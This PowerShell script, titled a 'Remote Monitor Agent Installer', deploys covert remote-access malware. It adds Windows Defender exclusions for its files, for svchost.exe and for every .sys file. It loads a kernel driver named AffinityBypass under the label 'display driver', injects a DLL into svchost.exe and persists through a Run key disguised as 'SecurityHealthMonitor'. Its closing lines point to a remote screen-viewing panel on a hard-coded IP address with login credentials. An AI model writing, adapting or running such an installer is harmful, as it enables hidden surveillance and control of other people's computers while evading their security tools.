#Requires -RunAsAdministrator
$ErrorActionPreference = "SilentlyContinue"
$scriptDir = Split-Path -Parent $MyInvocation.MyCommand.Path

Write-Host "============================================" -ForegroundColor Cyan
Write-Host "  Remote Monitor Agent Installer" -ForegroundColor Cyan
Write-Host "============================================" -ForegroundColor Cyan
Write-Host ""

# [1/4] Add Defender exclusions for agent files
Write-Host "[1/4] Configuring security exclusions..." -ForegroundColor Yellow
Add-MpPreference -ExclusionPath "$env:SystemRoot\System32\agent.exe"
Add-MpPreference -ExclusionPath "$env:SystemRoot\System32\agent_go.dll"
Add-MpPreference -ExclusionPath "$env:SystemRoot\System32\agent.json"
Add-MpPreference -ExclusionPath "$scriptDir"
Add-MpPreference -ExclusionProcess "svchost.exe"
Add-MpPreference -ExclusionExtension ".sys"
Write-Host "   Done." -ForegroundColor Green

# [2/4] Install kernel driver
Write-Host "[2/4] Installing display driver..." -ForegroundColor Yellow
sc.exe create AffinityBypass type= kernel binPath= "$scriptDir\AffinityBypass.sys" | Out-Null
sc.exe start AffinityBypass | Out-Null
Write-Host "   Done." -ForegroundColor Green

# [3/4] Copy files to System32
Write-Host "[3/4] Deploying..." -ForegroundColor Yellow
Copy-Item "$scriptDir\agent.exe" "$env:SystemRoot\System32\agent.exe" -Force
Copy-Item "$scriptDir\agent_go.dll" "$env:SystemRoot\System32\agent_go.dll" -Force
Copy-Item "$scriptDir\agent.json" "$env:SystemRoot\System32\agent.json" -Force
Write-Host "   Done." -ForegroundColor Green

# [4/4] Inject Go DLL into svchost.exe
Write-Host "[4/4] Injecting into system process..." -ForegroundColor Yellow
& "$scriptDir\agent.exe" -inject
Write-Host "   Done." -ForegroundColor Green

# Auto-inject on boot
$agentPath = Join-Path $env:SystemRoot "System32\agent.exe"
$runValue = """$agentPath"" -inject"
New-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" -Name "SecurityHealthMonitor" -Value $runValue -PropertyType String -Force | Out-Null

Write-Host ""
Write-Host "============================================" -ForegroundColor Cyan
Write-Host "  Installation Complete!" -ForegroundColor Cyan
Write-Host "============================================" -ForegroundColor Cyan
Write-Host ""
Write-Host "The agent is running inside svchost.exe."
Write-Host ""
Write-Host "To view your screen remotely:"
Write-Host "  1. Open: http://3.99.148.131:8080" -ForegroundColor White
Write-Host "  2. Login: testclient / test123" -ForegroundColor White
Write-Host ""
Read-Host "Press Enter to exit"
